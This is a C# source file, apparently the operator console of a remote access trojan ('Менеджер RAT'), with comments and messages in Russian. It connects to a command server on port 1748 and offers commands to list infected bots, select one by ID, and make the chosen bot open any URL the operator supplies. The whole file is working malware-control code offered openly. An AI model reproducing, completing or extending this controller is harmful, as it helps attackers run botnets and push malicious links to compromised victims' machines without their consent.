using System;
using System.IO;
using System.Net.Sockets;
using System.Threading;

namespace Manager
{
    internal class Program
    {
        private static TcpClient _server;
        private static BinaryReader _reader;
        private static BinaryWriter _writer;
        private static NetworkStream _stream;
        private static string _serverIp = "127.0.0.1";
        private static int _serverPort = 1748;

        private static void Main(string[] args)
        {
            // Получаем IP адрес из аргументов командной строки или файла конфигурации
            if (args.Length > 0)
            {
                _serverIp = args[0];
                Console.WriteLine($"Используется IP из аргумента: {_serverIp}");
            }
            else
            {
                // Проверяем файл конфигурации
                string configFile = "server_config.txt";
                if (File.Exists(configFile))
                {
                    string config = File.ReadAllText(configFile).Trim();
                    if (!string.IsNullOrEmpty(config))
                    {
                        _serverIp = config;
                        Console.WriteLine($"Используется IP из файла конфигурации: {_serverIp}");
                    }
                }
            }

            Console.WriteLine("=== Менеджер RAT ===");
            Console.WriteLine($"Подключение к серверу {_serverIp}:{_serverPort}...");

            try
            {
                _server = new TcpClient();
                _server.Connect(_serverIp, _serverPort);
                _stream = _server.GetStream();
                _writer = new BinaryWriter(_stream);
                _reader = new BinaryReader(_stream);

                _writer.Write("Manager");
                _writer.Flush();

                Console.WriteLine("Подключено к серверу!");
                Console.WriteLine("\nДоступные команды:");
                Console.WriteLine("  refresh - обновить список ботов");
                Console.WriteLine("  list - показать список ботов");
                Console.WriteLine("  connect <ID> - подключиться к боту");
                Console.WriteLine("  link <URL> - открыть ссылку на подключенном боте");
                Console.WriteLine("  exit - выход");
                Console.WriteLine();

                Thread listenThread = new Thread(ListenServer);
                listenThread.IsBackground = true;
                listenThread.Start();

                while (true)
                {
                    Console.Write("> ");
                    string command = Console.ReadLine()?.Trim()?.ToLower();

                    if (string.IsNullOrEmpty(command))
                        continue;

                    if (command == "exit")
                        break;

                    try
                    {
                        if (command == "refresh")
                        {
                            _writer.Write("Refresh");
                            _writer.Flush();
                        }
                        else if (command == "list")
                        {
                            _writer.Write("Bot List");
                            _writer.Flush();
                        }
                        else if (command.StartsWith("connect "))
                        {
                            string botId = command.Substring(8).Trim();
                            _writer.Write("Bot Connect");
                            _writer.Flush();
                            Thread.Sleep(100);
                            _writer.Write(botId);
                            _writer.Flush();
                        }
                        else if (command.StartsWith("link "))
                        {
                            string url = command.Substring(5).Trim();
                            _writer.Write("Open link");
                            _writer.Flush();
                            Thread.Sleep(100);
                            _writer.Write(url);
                            _writer.Flush();
                            Console.WriteLine($"Команда отправлена: открыть {url}");
                        }
                        else
                        {
                            Console.WriteLine("Неизвестная команда");
                        }
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine($"Ошибка отправки команды: {ex.Message}");
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Ошибка подключения: {ex.Message}");
            }
            finally
            {
                _stream?.Close();
                _server?.Close();
            }
        }

        private static void ListenServer()
        {
            while (true)
            {
                try
                {
                    if (_stream.DataAvailable)
                    {
                        string response = _reader.ReadString();
                        Console.WriteLine($"\n[Сервер] {response}");
                        Console.Write("> ");
                    }
                    Thread.Sleep(100);
                }
                catch
                {
                    break;
                }
            }
        }
    }
}

